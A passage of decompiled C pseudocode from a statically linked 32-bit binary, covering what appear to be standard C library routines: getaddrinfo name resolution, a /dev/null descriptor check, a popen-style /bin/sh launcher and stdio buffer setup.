                local_a24 = (uint ****)0x0;
                local_a20 = (uint ****)0x0;
                local_a1c = 0;
                local_a88 = (uint ***)0x0;
                goto LAB_08099ebc;
              }
              if (cVar12 == '\0') {
                iVar17 = *in_GS_OFFSET;
LAB_0809ba4a:
                FUN_080dc100(iVar29);
                if (*(int *)(iVar17 + -0xc) == -1) goto LAB_0809ba7b;
              }
              else {
                local_a90 = (uint *****)0xffffffff;
                local_a8c = (uint ******)0x0;
                bVar40 = false;
                do {
                  if ((char)local_a1c != '\0') {
                    FUN_08082ae0(local_a28);
                  }
                  FUN_08082ae0(local_a24);
                  FUN_08082ae0(local_a20);
                  local_a28 = (uint *******)0x0;
                  local_a24 = (uint ****)0x0;
                  local_a20 = (uint ****)0x0;
                  local_a1c = 0;
                  if (bVar40) {
                    iVar17 = *in_GS_OFFSET;
                    *(undefined4 *)(iVar17 + -0xc) = 0xffffffff;
                    *(undefined4 *)(iVar17 + -0x10) = 0x10;
                    break;
                  }
                  local_a3c = 0;
                  if ((param_3[1] == 0) &&
                     (pcVar26 = (code *)FUN_080dd6f0(local_a38,"gethostbyname4_r"),
                     pcVar26 != (code *)0x0)) {
                    iVar17 = *in_GS_OFFSET;
                    while (uVar21 = (*pcVar26)(local_a80,&local_a28,local_94c,local_948,
                                               iVar17 + -0x10,iVar17 + -0xc,0), local_a34 = uVar21,
                          uVar21 != 1) {
                      local_a28 = (uint *******)0x0;
                      iVar8 = *(int *)(iVar17 + -0xc);
                      if (((uVar21 != 0xfffffffe) || (*(int *)(iVar17 + -0x10) != 0x22)) ||
                         (iVar8 != -1)) {
                        if (iVar8 == 2) {
                          local_a3c = 0xfffffffd;
                        }
                        else {
                          local_a3c = (uint)(iVar8 == 4);
                        }
                        goto LAB_0809bbb9;
                      }
                      cVar13 = FUN_080ceb40(&local_94c);
                      if (cVar13 == '\0') goto LAB_0809b821;
                    }
                    local_a3c = 1;
                    if (((*param_3 & 2) != 0) && (local_a24 == (uint ****)0x0)) {
                      ppppuVar15 = (uint ****)FUN_08084400(local_a28[1]);
                      if (ppppuVar15 == (uint ****)0x0) {
LAB_0809b821:
                        FUN_080dc100(iVar29);
                        goto LAB_0809bb68;
                      }
                      local_a24 = ppppuVar15;
                    }
                    if (local_a28 != (uint *******)0x0) {
                      cVar13 = '\0';
                      pppppppuVar24 = local_a28;
                      pppppppuVar25 = (uint *******)&local_a28;
                      do {
                        ppppppuVar22 = pppppppuVar24[2];
                        ppppppuVar30 = (uint ******)param_3[1];
                        pppppppuVar20 = (uint *******)*pppppppuVar24;
                        pppppppuVar35 = pppppppuVar24;
                        cVar11 = cVar12;
                        if (ppppppuVar22 == (uint ******)0x2) {
                          if (ppppppuVar30 == (uint ******)0xa) {
                            if ((*param_3 & 8) == 0) goto LAB_0809bc2e;
                            pppppppuVar24[2] = (uint ******)0xa;
                            pppppppuVar24[5] = (uint ******)0xffff0000;
                            pppppppuVar24[6] = pppppppuVar24[3];
                            pppppppuVar24[4] = (uint ******)0x0;
                            pppppppuVar24[3] = (uint ******)0x0;
                          }
                          else if ((ppppppuVar30 != (uint ******)0x0) &&
                                  (ppppppuVar30 != (uint ******)0x2)) {
LAB_0809bc2e:
                            *pppppppuVar25 = (uint ******)pppppppuVar20;
                            pppppppuVar35 = pppppppuVar25;
                            cVar11 = cVar13;
                          }
                        }
                        else if (ppppppuVar30 != (uint ******)0x0) {
                          if (ppppppuVar22 != ppppppuVar30) goto LAB_0809bc2e;
                          if (ppppppuVar22 == (uint ******)0xa) {
                            local_a1c._0_2_ = CONCAT11(1,(char)local_a1c);
                          }
                        }
                        cVar13 = cVar11;
                        pppppppuVar24 = pppppppuVar20;
                        pppppppuVar25 = pppppppuVar35;
                      } while (pppppppuVar20 != (uint *******)0x0);
                      if (cVar13 != '\0') {
                        local_a3c = 0;
                      }
                    }
LAB_0809bbb9:
                    local_a8c = (uint ******)local_a3c;
                    bVar28 = (char)uVar21 * '\x02' + 4;
                  }
                  else if ((((*param_3 & 2) == 0) ||
                           (iVar17 = FUN_080dd6f0(local_a38,"gethostbyname3_r"), iVar17 == 0)) &&
                          (iVar17 = FUN_080dd6f0(local_a38,"gethostbyname2_r"), iVar17 == 0)) {
                    iVar17 = *in_GS_OFFSET;
                    bVar28 = 2;
                    local_a34 = 0xffffffff;
                    *(undefined4 *)(iVar17 + -0xc) = 0xffffffff;
                    *(undefined4 *)(iVar17 + -0x10) = 0x10;
                  }
                  else {
                    uVar21 = param_3[1];
                    if ((uVar21 == 10) || (uVar21 == 0)) {
                      local_a68 = FUN_08097f50(param_3,&local_94c,&local_a28,&local_a34,&local_a3c);
                      if (local_a68 != 0) {
LAB_0809b96c:
                        FUN_080dc100(iVar29);
                        goto LAB_0809b984;
                      }
                      local_a8c = (uint ******)local_a3c;
                      local_a90 = (uint *****)local_a34;
                      uVar23 = param_3[1];
                      if (((uVar23 & 0xfffffffd) == 0) ||
                         (((uVar23 == 10 && (uVar23 = *param_3, (uVar23 & 8) != 0)) &&
                          (((uVar23 & 0x10) != 0 || (local_a1c._1_1_ == '\0'))))))
                      goto LAB_0809b683;
                    }
                    else {
                      uVar23 = uVar21 & 0xfffffffd;
                      if ((uVar21 & 0xfffffffd) == 0) {
LAB_0809b683:
                        local_a60 = &local_a34;
                        local_a94 = &local_a3c;
                        local_a68 = FUN_08097f50(param_3,&local_94c,&local_a28,local_a60,local_a94);
                        if (local_a68 != 0) goto LAB_0809b96c;
                        uVar23 = 0;
                        if (param_3[1] == 2) {
                          local_a8c = (uint ******)local_a3c;
                          local_a90 = (uint *****)local_a34;
                          uVar23 = local_a34;
                        }
                      }
                    }
                    ppppuVar15 = local_a20;
                    if ((local_a90 == (uint *****)0x1) || (uVar23 = local_a34, local_a34 == 1)) {
                      ppppuVar27 = local_a24;
                      if (((*param_3 & 2) != 0) && (local_a24 == (uint ****)0x0)) {
                        pcVar26 = (code *)FUN_080dd6f0(local_a38,"getcanonname_r",uVar23,uVar23);
                        local_9f8[0] = local_a80;
                        if (pcVar26 != (code *)0x0) {
                          if (ppppuVar15 == (uint ****)0x0) {
                            ppppuVar15 = local_a80;
                          }
                          iVar17 = (*pcVar26)(ppppuVar15,local_120,0x100,local_9f8,
                                              *in_GS_OFFSET + -0x10,*in_GS_OFFSET + -0xc,local_a80,
                                              local_a80);
                          if (iVar17 != 1) {
                            local_9f8[0] = local_a80;
                          }
                        }
                        ppppuVar27 = (uint ****)FUN_08084400(local_9f8[0]);
                        if (ppppuVar27 == (uint ****)0x0) goto LAB_0809b821;
                      }
                      local_a24 = ppppuVar27;
                      local_a34 = 1;
                      bVar28 = 6;
                    }
                    else if (local_a90 == (uint *****)0xfffffffe) {
                      local_a34 = 0xfffffffe;
                      bVar28 = 0;
                    }
                    else if (local_a34 == 0xffffffff) {
                      bVar28 = 2;
                      if (local_a90 != (uint *****)0xffffffff) {
                        bVar28 = ((char)local_a90 + '\x02') * '\x02';
                        local_a34 = (uint)local_a90;
                      }
                    }
                    else {
                      bVar28 = (char)local_a34 * '\x02' + 4;
                    }
                  }
                  uVar21 = *(uint *)(local_a38 + 4) >> (bVar28 & 0x1f) & 3;
                  if (uVar21 == 1) break;
                  bVar40 = uVar21 == 2;
                  iVar17 = local_a38 + 8;
                  piVar3 = (int *)(local_a38 + 8);
                  local_a38 = iVar17;
                } while (*piVar3 != 0);
                FUN_080dc100(iVar29);
                if ((0xfffffffd < local_a34) && (*(int *)(*in_GS_OFFSET + -0xc) == -1)) {
LAB_0809ba7b:
                  local_a68 = 0xb;
                  goto LAB_0809b984;
                }
                if ((local_a3c != 0) && (local_a8c != (uint ******)0x0)) {
                  if ((local_a8c == (uint ******)0xfffffffd) && (local_a3c == 0xfffffffd)) {
                    local_a68 = 3;
                  }
                  else {
                    local_a68 = 5;
                  }
                  goto LAB_0809b984;
                }
              }
              if (local_a28 != (uint *******)0x0) {
LAB_0809b4a6:
                ppppuVar15 = local_a24;
                if ((*param_3 & 2) != 0) {
                  if ((*param_3 & 0x80) != 0) {
                    ppppppuVar22 = (uint ******)local_a24;
                    if (local_a24 == (uint ****)0x0) {
                      ppppppuVar22 = local_a9c;
                      ppppuVar15 = (uint ****)0x0;
                    }
                    goto LAB_0809a456;
                  }
                  goto LAB_0809a481;
                }
                goto LAB_08099d22;
              }
              goto LAB_0809ad8f;
            }
            DAT_081a1738 = DAT_081a1738 + 1;
            if (DAT_081a1738 < 0x65) {
              local_a28 = (uint *******)0x0;
              goto LAB_0809ab64;
            }
            DAT_081a1738 = 0;
LAB_0809b2b6:
            local_a28 = (uint *******)0x0;
            if (DAT_081a1b2d != '\0') goto LAB_0809ab64;
            iVar29 = *in_GS_OFFSET;
            local_9f8[0] = (uint ****)0x0;
            iVar17 = FUN_0809d0d0(local_a80,local_9f8,iVar29 + -0xc);
            ppppuVar15 = local_9f8[0];
            if (local_9f8[0] == (uint ****)0x0) {
              if (iVar17 == 0) goto LAB_0809ad8f;
              if (DAT_081a1738 == 0) {
                if (*(int *)(iVar29 + -0xc) == -1) {
                  if (*(int *)(iVar29 + -0x10) == 0xc) goto LAB_0809a4a4;
                }
                else if (*(int *)(iVar29 + -0xc) == 2) {
                  local_a68 = 3;
                  local_a88 = (uint ***)0x0;
                  goto LAB_08099ebc;
                }
LAB_0809bb3f:
                local_a88 = (uint ***)0x0;
                local_a68 = 0xb;
                goto LAB_08099ebc;
              }
LAB_0809b58c:
              if (local_a28 == (uint *******)0x0) goto LAB_0809ab64;
              goto LAB_0809b4a6;
            }
            pppuVar7 = *local_9f8[0];
            pppuVar37 = local_9f8[0][3];
            pppppppuVar24 = (uint *******)FUN_080833d0(pppuVar7,0x20);
            if (pppppppuVar24 == (uint *******)0x0) {
LAB_0809ba95:
              FUN_08082ae0(ppppuVar15);
              local_a68 = 10;
            }
            else {
              local_a1c = CONCAT31(local_a1c._1_3_,1);
              if ((int)pppuVar7 < 1) {
                ppppuVar27 = local_a24;
                if ((((*param_3 & 2) != 0) && (ppppuVar15[1] != (uint ***)0x0)) &&
                   (ppppuVar27 = (uint ****)FUN_08084400(ppppuVar15[1]), ppppuVar15 = local_9f8[0],
                   ppppuVar27 == (uint ****)0x0)) goto LAB_0809ba95;
              }
              else {
                local_a88 = ppppuVar15[2];
                local_a90 = (uint *****)0x0;
                local_a94 = (uint *)0x0;
                do {
                  ppppppuVar30 = (uint ******)(uint)*(byte *)((int)local_a88 + (int)local_a94);
                  ppppppuVar22 = (uint ******)param_3[1];
                  if (*(byte *)((int)local_a88 + (int)local_a94) == 2) {
                    if (ppppppuVar22 == (uint ******)0xa) {
                      if ((*param_3 & 8) != 0) {
                        pppppppuVar25 = pppppppuVar24 + (int)local_a90 * 8;
                        pppppppuVar25[2] = (uint ******)0xa;
                        ppppppuVar22 = (uint ******)*pppuVar37;
                        pppppppuVar25[5] = (uint ******)0xffff0000;
                        pppppppuVar25[6] = ppppppuVar22;
                        iVar29 = 4;
                        goto LAB_0809b385;
                      }
                    }
                    else {
                      ppppppuVar30 = (uint ******)0x2;
                      iVar29 = 4;
                      if (((uint)ppppppuVar22 & 0xfffffffd) == 0) goto LAB_0809b372;
                    }
                    pppuVar37 = pppuVar37 + 1;
                  }
                  else if ((ppppppuVar22 == (uint ******)0x0) || (ppppppuVar30 == ppppppuVar22)) {
                    iVar29 = 0x10;
LAB_0809b372:
                    pppppppuVar25 = pppppppuVar24 + (int)local_a90 * 8;
                    if ((ppppppuVar22 == (uint ******)0x0) || (ppppppuVar30 == ppppppuVar22)) {
                      pppppppuVar25[2] = ppppppuVar30;
                      *(undefined4 *)((int)pppppppuVar25 + iVar29 + 8) =
                           *(undefined4 *)((int)pppuVar37 + iVar29 + -4);
                      if (3 < iVar29 - 1U) {
                        uVar21 = 0;
                        do {
                          *(undefined4 *)((int)pppppppuVar25 + uVar21 + 0xc) =
                               *(undefined4 *)((int)pppuVar37 + uVar21);
                          uVar21 = uVar21 + 4;
                        } while (uVar21 < iVar29 - 4U);
                      }
                      local_a88 = ppppuVar15[2];
                      if (*(char *)((int)local_a88 + (int)local_a94) == '\n') {
                        local_a1c._0_2_ = CONCAT11(1,(char)local_a1c);
                      }
                    }
LAB_0809b385:
                    pppuVar37 = (uint ***)((int)pppuVar37 + iVar29);
                    local_a90 = (uint *****)((int)local_a90 + 1);
                    *pppppppuVar25 = (uint ******)(pppppppuVar24 + (int)local_a90 * 8);
                  }
                  else {
                    pppuVar37 = pppuVar37 + 4;
                  }
                  local_a94 = (uint *)((int)local_a94 + 1);
                } while ((int)local_a94 < (int)*ppppuVar15);
                ppppuVar27 = local_a24;
                if ((((*param_3 & 2) != 0) && (ppppuVar15[1] != (uint ***)0x0)) &&
                   (ppppuVar27 = (uint ****)FUN_08084400(ppppuVar15[1]), ppppuVar15 = local_9f8[0],
                   ppppuVar27 == (uint ****)0x0)) goto LAB_0809ba95;
                local_a24 = ppppuVar27;
                ppppuVar27 = local_a24;
                if (local_a90 != (uint *****)0x0) {
                  pppppppuVar24[(int)local_a90 * 8 + -8] = (uint ******)0x0;
                  local_a28 = pppppppuVar24;
                  FUN_08082ae0(ppppuVar15);
                  goto LAB_0809b58c;
                }
              }
              local_a24 = ppppuVar27;
              FUN_08082ae0(ppppuVar15);
              local_a68 = 2;
            }
            FUN_08082ae0(pppppppuVar24);
            local_a1c = local_a1c & 0xffffff00;
            if (bVar39) {
              local_a88 = (uint ***)0x0;
              goto LAB_0809a9c1;
            }
            FUN_08082ae0(local_a24);
            FUN_08082ae0(local_a20);
            if (local_94c != local_a7c) {
              FUN_08082ae0(local_94c);
            }
          }
          local_a68 = -local_a68;
          ppppppuVar22 = local_a48;
          while (ppppppuVar22 != (uint ******)0x0) {
            ppppppuVar30 = (uint ******)ppppppuVar22[7];
            FUN_08082ae0(ppppppuVar22[6]);
            FUN_08082ae0(ppppppuVar22);
            ppppppuVar22 = ppppppuVar30;
          }
        }
        else {
LAB_08099aae:
          local_a7c = local_93c;
          local_a84 = (uint *******)&local_53c;
          local_948 = 0x400;
          puVar33 = &DAT_0814f5f4;
          local_94c = local_a7c;
          if (uVar21 != 0) goto LAB_08099af0;
joined_r0x08099ac2:
          if (uVar23 != 0) {
            do {
              if (((puVar33[2] & 2) != 0) || (puVar33[1] == uVar23)) goto LAB_08099b90;
              puVar32 = puVar33 + 5;
              if (*(char *)((int)puVar33 + 0x1e) == '\0') goto LAB_08099b0c;
              puVar33 = puVar32;
            } while (uVar21 == 0);
LAB_08099af0:
            while (*puVar33 != uVar21) {
              if (*(char *)((int)puVar33 + 0x1e) == '\0') {
                local_a68 = -7;
                goto LAB_08099b1b;
              }
              if (puVar33[5] == uVar21) {
                puVar33 = puVar33 + 5;
                break;
              }
              pcVar1 = (char *)((int)puVar33 + 0x32);
              puVar33 = puVar33 + 10;
              if (*pcVar1 == '\0') goto LAB_08099b0c;
            }
            goto joined_r0x08099ac2;
          }
LAB_08099b90:
          if (ppcVar36 == (char **)0x0) {
            bVar28 = (byte)puVar33[2];
            local_538[1] = 0;
LAB_08099bb7:
            local_53c = (uint *******)*puVar33;
            if ((bVar28 & 2) == 0) {
              uVar23 = puVar33[1];
            }
            local_538[0] = uVar23;
            local_530[0] = '\x01';
            goto LAB_08099bde;
          }
          bVar28 = (byte)puVar33[2];
          if ((bVar28 & 1) == 0) {
            if ((int)ppcVar36[1] < 0) {
              if (*(char *)((int)puVar33 + 10) == '\0') goto LAB_0809ae0a;
              local_a68 = FUN_08097c50(local_a84,&local_94c);
              if (local_a68 == 0) goto LAB_08099bde;
              local_a68 = -local_a68;
              goto LAB_0809adab;
            }
            uVar14 = (ushort)ppcVar36[1];
            local_538[1] = (uint)(ushort)(uVar14 << 8 | uVar14 >> 8);
            goto LAB_08099bb7;
          }
          local_a68 = -8;
        }
      }
      else {
        local_a30 = param_2;
        local_a2c = FUN_080bd0b0(param_2,local_9f8,10);
        if (*(char *)local_9f8[0] != '\0') {
          if ((*param_3 & 0x400) != 0) goto LAB_0809a28a;
          local_a2c = -1;
        }
        local_948 = 0x400;
        local_94c = local_93c;
        pppppppuVar24 = (uint *******)&local_53c;
        for (iVar29 = 0x28; iVar29 != 0; iVar29 = iVar29 + -1) {
          *pppppppuVar24 = (uint ******)0x0;
          pppppppuVar24 = pppppppuVar24 + (uint)bVar41 * -2 + 1;
        }
        uVar23 = param_3[3];
        uVar21 = param_3[2];
        if (uVar23 != 0 || uVar21 != 0) {
          ppcVar36 = &local_a30;
          goto LAB_08099aae;
        }
        if (-1 < local_a2c) {
          uVar31 = (uint)(ushort)((ushort)local_a2c << 8 | (ushort)local_a2c >> 8);
          goto LAB_0809a35f;
        }
        puVar33 = (uint *)&DAT_0814f5e0;
LAB_0809ae0a:
        local_948 = 0x400;
        if (*(char *)((int)puVar33 + 0x1e) != '\0') {
          iVar29 = 0;
          do {
            if ((((puVar33[7] & 1) == 0) && ((param_3[2] == 0 || (param_3[2] == puVar33[5])))) &&
               ((param_3[3] == 0 || (((puVar33[7] & 2) != 0 || (param_3[3] == puVar33[6])))))) {
              iVar17 = FUN_08097c50(&local_53c + iVar29 * 4,&local_94c);
              iVar29 = iVar29 + (uint)(iVar17 == 0);
            }
            pcVar1 = (char *)((int)puVar33 + 0x32);
            puVar33 = puVar33 + 5;
          } while (*pcVar1 != '\0');
          if (local_530[0] != '\0') goto LAB_08099bde;
        }
        local_a68 = -8;
LAB_0809adab:
        local_a7c = local_93c;
        if (local_94c != local_a7c) {
          FUN_08082ae0(local_94c);
        }
      }
LAB_08099b1b:
      FUN_080d7f00(local_a44);
    }
    else {
      uVar21 = *param_3;
      if ((uVar21 < 0x800) && (((uVar21 & 2) == 0 || (local_a9c != (uint ******)0x0)))) {
        uVar23 = param_3[1];
        bVar39 = (uVar23 & 0xfffffffd) != 0;
        if (!bVar39 || uVar23 == 10) {
          local_a44 = (undefined2 *)0x0;
          local_a40 = 0;
          local_a4a = '\0';
          local_a49 = '\0';
          cVar9 = bVar39 && uVar23 != 10;
          if ((uVar21 & 0x20) != 0) goto LAB_0809a240;
          goto LAB_08099a5e;
        }
        local_a68 = -6;
      }
      else {
        local_a68 = -1;
      }
    }
  }
  else {
    if ((*(char *)param_1 != '*') || (*(char *)((int)param_1 + 1) != '\0')) {
      if ((param_2 != (char *)0x0) && ((*param_2 == '*' && (param_2[1] == '\0')))) {
        param_2 = (char *)0x0;
      }
      goto LAB_080999f9;
    }
    if (param_2 != (char *)0x0) {
      local_a9c = (uint ******)0x0;
      goto LAB_0809a2aa;
    }
LAB_0809a299:
    local_a68 = -2;
  }
LAB_08099b30:
  if (local_20 == in_GS_OFFSET[5]) {
    return local_a68;
  }
LAB_0809bb1f:
  FUN_08096780();
LAB_08099b0c:
  local_a68 = -7 - (uint)(uVar21 == 0);
  goto LAB_08099b1b;
  while( true ) {
    uVar23 = uVar21 >> 1;
    if (0 < iVar17) {
      local_a94 = (uint *)(puVar4 + 0xc);
      uVar23 = uVar21 - 1 >> 1;
    }
    uVar21 = uVar23;
    if (uVar21 == 0) break;
LAB_0809a790:
    puVar4 = (undefined2 *)((int)local_a94 + ((uVar21 & 0xfffffffe) + (uVar21 >> 1)) * 4 * 2);
    iVar17 = thunk_FUN_080840e0(&local_984,puVar4 + 4,0x10);
    if (iVar17 == 0) {
      if (puVar4 != (undefined2 *)0x0) {
        *(undefined2 *)((int)pppppppuVar20 + 0x1e) = *puVar4;
        pppppppuVar20[8] = *(uint *******)(puVar4 + 2);
      }
      break;
    }
  }
LAB_0809a6c7:
  if ((local_a90 == (uint *****)0xa) && (pppppuVar16 == (uint *****)0x2)) {
    if ((pppppppuVar20[2] != (uint ******)0x0) ||
       ((pppppppuVar20[3] != (uint ******)0x0 || (pppppppuVar20[4] != (uint ******)0xffff0000)))) {
      if (local_20 == in_GS_OFFSET[5]) {
        FUN_080691e0("IN6_IS_ADDR_V4MAPPED (sin6->sin6_addr.s6_addr32)","getaddrinfo.c",0x9e6,
                     "getaddrinfo");
      }
      goto LAB_0809bb1f;
    }
    *(undefined1 *)(pppppppuVar20 + 7) = 0x10;
    *(undefined2 *)pppppppuVar20 = 2;
    local_a90 = (uint *****)0xa;
    pppppppuVar20[1] = pppppppuVar20[5];
  }
LAB_0809a0c3:
  do {
    pppppuVar16 = local_a98[6];
    if (pppppuVar16 == (uint *****)0x0) {
      ppppppuVar22 = (uint ******)local_a98[7];
    }
    else {
      if (local_a84 != (uint *******)0x0) {
        if (local_20 == in_GS_OFFSET[5]) {
          FUN_080691e0("canonname == NULL","getaddrinfo.c",0x9fd,"getaddrinfo");
        }
        goto LAB_0809bb1f;
      }
      local_a98[6] = (uint *****)0x0;
      ppppppuVar22 = (uint ******)local_a98[7];
      local_a84 = (uint *******)pppppuVar16;
    }
    if (ppppppuVar22 == (uint ******)0x0) {
      if (local_a9c != (uint ******)0xffffffff) {
        FUN_08093a90(local_a9c);
      }
      goto LAB_0809a53c;
    }
    local_a8c = (uint ******)((int)local_a8c + 1);
    pppppppuVar20 = pppppppuVar35 + 0xb;
    pppppppuVar35[0x14] = (uint ******)0xffffffff;
    pppppppuVar35[10] = ppppppuVar22;
    pppppppuVar25[(int)local_a8c] = local_a8c;
    if ((local_a98[4] != ppppppuVar22[4]) ||
       (iVar17 = thunk_FUN_080840e0(local_a98[5],ppppppuVar22[5],ppppppuVar22[4]), iVar17 != 0))
    goto LAB_0809a119;
    bVar28 = *(byte *)(pppppppuVar35 + 7);
    uVar21 = (uint)bVar28;
    if (bVar28 < 4) {
      if ((uVar21 != 0) &&
         (*(undefined1 *)pppppppuVar20 = *(undefined1 *)pppppppuVar35, (bVar28 & 2) != 0)) {
        *(undefined2 *)((int)pppppppuVar35 + uVar21 + 0x2a) =
             *(undefined2 *)((int)pppppppuVar35 + (uVar21 - 2));
      }
    }
    else {
      *pppppppuVar20 = *pppppppuVar35;
      *(undefined4 *)((int)pppppppuVar35 + uVar21 + 0x28) =
           *(undefined4 *)((int)pppppppuVar35 + (uVar21 - 4));
      iVar17 = (int)pppppppuVar20 - (int)((uint)(pppppppuVar35 + 0xc) & 0xfffffffc);
      puVar18 = (undefined4 *)((int)pppppppuVar35 - iVar17);
      puVar38 = (undefined4 *)((uint)(pppppppuVar35 + 0xc) & 0xfffffffc);
      for (uVar21 = iVar17 + uVar21 >> 2; uVar21 != 0; uVar21 = uVar21 - 1) {
        *puVar38 = *puVar18;
        puVar18 = puVar18 + (uint)bVar41 * -2 + 1;
        puVar38 = puVar38 + (uint)bVar41 * -2 + 1;
      }
    }
    *(byte *)(pppppppuVar35 + 0x12) = bVar28;
    *(undefined1 *)((int)pppppppuVar35 + 0x49) = *(undefined1 *)((int)pppppppuVar35 + 0x1d);
    *(undefined2 *)((int)pppppppuVar35 + 0x4a) = *(undefined2 *)((int)pppppppuVar35 + 0x1e);
    pppppppuVar35[0x13] = pppppppuVar35[8];
    pppppppuVar35 = pppppppuVar20;
    local_a98 = ppppppuVar22;
  } while( true );
}

// ---- FUN_080a2d70 @ 080a2d70 ----
void __regparm3 FUN_080a2d70(int param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  int *in_GS_OFFSET;
  undefined1 local_88 [16];
  uint local_78;
  int local_68;
  int local_64;
  undefined4 uStack_14;
  
  uStack_14 = 0x80a2d7d;
  iVar1 = FUN_08093ab0(param_1,1);
  if ((iVar1 == -1) && (*(int *)(*in_GS_OFFSET + -0x10) == 9)) {
    if (param_2 == 0x20000) {
      iVar1 = 0x103;
      pcVar2 = "/dev/null";
    }
    else {
      iVar1 = 0x107;
      pcVar2 = "/dev/full";
    }
    iVar3 = FUN_08093d70(pcVar2,param_2,0);
    if ((((param_1 != iVar3) || (iVar3 = FUN_08092c50(param_1,local_88), iVar3 != 0)) ||
        ((local_78 & 0xf000) != 0x2000)) || (local_68 != iVar1 || local_64 != 0)) {
      do {
      } while( true );
    }
  }
  return;
}

// ---- FUN_080c9bb0 @ 080c9bb0 ----
uint * FUN_080c9bb0(uint *param_1,int param_2,char *param_3)

{
  char cVar1;
  uint *puVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  int *in_GS_OFFSET;
  bool bVar7;
  int iVar8;
  uint local_b0;
  uint local_ac;
  code *local_98;
  undefined4 local_94;
  uint local_88 [2];
  char *local_80;
  undefined *local_7c;
  undefined *local_78;
  int local_74;
  undefined4 local_70;
  undefined1 local_6c [76];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80c9bbd;
  local_20 = in_GS_OFFSET[5];
  cVar1 = *param_3;
  if (cVar1 == '\0') {
LAB_080c9c10:
    *(undefined4 *)(*in_GS_OFFSET + -0x10) = 0x16;
  }
  else {
    iVar4 = 0;
    uVar6 = 0;
    uVar5 = 0;
    do {
      if (cVar1 == 'r') {
        uVar5 = 1;
      }
      else if (cVar1 == 'w') {
        uVar6 = 1;
      }
      else {
        if (cVar1 != 'e') goto LAB_080c9c10;
        iVar4 = 1;
      }
      cVar1 = param_3[1];
      param_3 = param_3 + 1;
    } while (cVar1 != '\0');
    if (uVar5 == uVar6) goto LAB_080c9c10;
    if (param_1[0xe] == 0xffffffff) {
      iVar3 = FUN_080d5d10(local_88,0x80000);
      if (-1 < iVar3) {
        if (uVar5 != 0) {
          local_b0 = 8;
        }
        else {
          local_b0 = 4;
        }
        local_ac = (uint)(uVar5 == 0);
        FUN_080d5060(local_6c);
        uVar6 = local_88[uVar5];
        if (uVar6 == uVar5) {
          uVar6 = FUN_08092a50(uVar5,0x406,0);
          if (-1 < (int)uVar6) {
            FUN_08093a40(local_88[uVar5]);
            local_88[uVar5] = uVar6;
            goto LAB_080c9cc7;
          }
        }
        else {
LAB_080c9cc7:
          iVar3 = FUN_080d4f00(local_6c,uVar6,uVar5);
          if (iVar3 == 0) {
            local_98 = FUN_080c99c0;
            local_94 = 0;
            FUN_0807a080(&local_98);
            iVar3 = in_GS_OFFSET[2];
            iVar8 = param_2;
            puVar2 = DAT_081a1aa8;
            if ((in_GS_OFFSET[3] == 0) && (DAT_081a1aa4 == 0)) {
              DAT_081a1a9c = 1;
            }
            else if (iVar3 == DAT_081a1aa4) {
              DAT_081a1aa0 = DAT_081a1aa0 + 1;
              iVar3 = DAT_081a1aa4;
            }
            else {
              LOCK();
              bVar7 = DAT_081a1a9c == 0;
              if (bVar7) {
                DAT_081a1a9c = 1;
              }
              UNLOCK();
              if (!bVar7) {
                FUN_0807a160(&DAT_081a1a9c);
                iVar8 = param_2;
                puVar2 = DAT_081a1aa8;
              }
            }
            for (; DAT_081a1aa4 = iVar3, puVar2 != (uint *)0x0; puVar2 = (uint *)puVar2[0x27]) {
              if ((uVar5 != puVar2[0xe]) &&
                 (param_2 = FUN_080d4e90(local_6c,puVar2[0xe]), param_2 != 0)) goto LAB_080c9e4e;
              iVar3 = DAT_081a1aa4;
            }
            local_80 = "sh";
            local_7c = &DAT_081447f9;
            local_78 = &DAT_081447fc;
            local_70 = 0;
            local_74 = iVar8;
            param_2 = FUN_080914a0(param_1 + 0x26,"/bin/sh",local_6c,0,local_88 + 2,DAT_081a14f4);
            if (param_2 == 0) {
              FUN_08093a40(local_88[uVar5]);
              puVar2 = local_88 + local_ac;
              if (iVar4 == 0) {
                FUN_08092a50(*puVar2,2,0);
              }
              param_1[0xe] = *puVar2;
              puVar2 = DAT_081a1aa8;
              DAT_081a1aa8 = param_1;
              param_1[0x27] = (uint)puVar2;
            }
LAB_080c9e4e:
            iVar4 = DAT_081a1a9c;
            if (in_GS_OFFSET[3] == 0) {
              if (DAT_081a1aa0 == 0) {
                DAT_081a1aa4 = 0;
                DAT_081a1a9c = 0;
              }
              else {
LAB_080c9f30:
                DAT_081a1aa0 = DAT_081a1aa0 + -1;
              }
            }
            else {
              if (DAT_081a1aa0 != 0) goto LAB_080c9f30;
              DAT_081a1aa4 = 0;
              LOCK();
              DAT_081a1a9c = 0;
              UNLOCK();
              if (1 < iVar4) {
                FUN_0807a240(&DAT_081a1a9c);
              }
            }
            FUN_0807a0d0(&local_98);
            FUN_080d4f90(local_6c);
            if (param_2 == 0) {
              *param_1 = *param_1 & 0xfffffff3 | local_b0;
              goto LAB_080c9c26;
            }
            *(int *)(*in_GS_OFFSET + -0x10) = param_2;
          }
        }
        FUN_08093a40(local_88[uVar5]);
        FUN_08093a40(local_88[local_ac]);
      }
    }
  }
  param_1 = (uint *)0x0;
LAB_080c9c26:
  if (local_20 != in_GS_OFFSET[5]) {
    FUN_08096780(param_2);
  }
  return param_1;
}

// ---- FUN_080cac20 @ 080cac20 ----
undefined4 FUN_080cac20(int param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  
  iVar1 = FUN_08082610(0x2000);
  if (iVar1 != 0) {
    iVar2 = *(int *)(param_1 + 0x58);
    if ((*(int *)(iVar2 + 0x18) != 0) && ((*(byte *)(param_1 + 0x3c) & 8) == 0)) {
      FUN_08082ae0(*(int *)(iVar2 + 0x18));
      iVar2 = *(int *)(param_1 + 0x58);
    }
    *(int *)(iVar2 + 0x18) = iVar1;
    *(int *)(iVar2 + 0x1c) = iVar1 + 0x2000;
    uVar3 = (*(int *)(param_1 + 0x3c) << 8) >> 8 & 0xfffffff7;
    *(short *)(param_1 + 0x3c) = (short)uVar3;
    *(char *)(param_1 + 0x3e) = (char)(uVar3 >> 0x10);
    return 1;
  }
  return 0xffffffff;
}

// ---- FUN_080cc220 @ 080cc220 ----
undefined4 FUN_080cc220(int param_1)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int *piVar5;
  int iVar6;
  int *in_GS_OFFSET;
  longlong lVar7;
  
  piVar5 = *(int **)(param_1 + 0x58);
  uVar1 = piVar5[3];
  if (uVar1 < (uint)piVar5[4]) {
    if (*(int *)(param_1 + 0x68) < 1) {
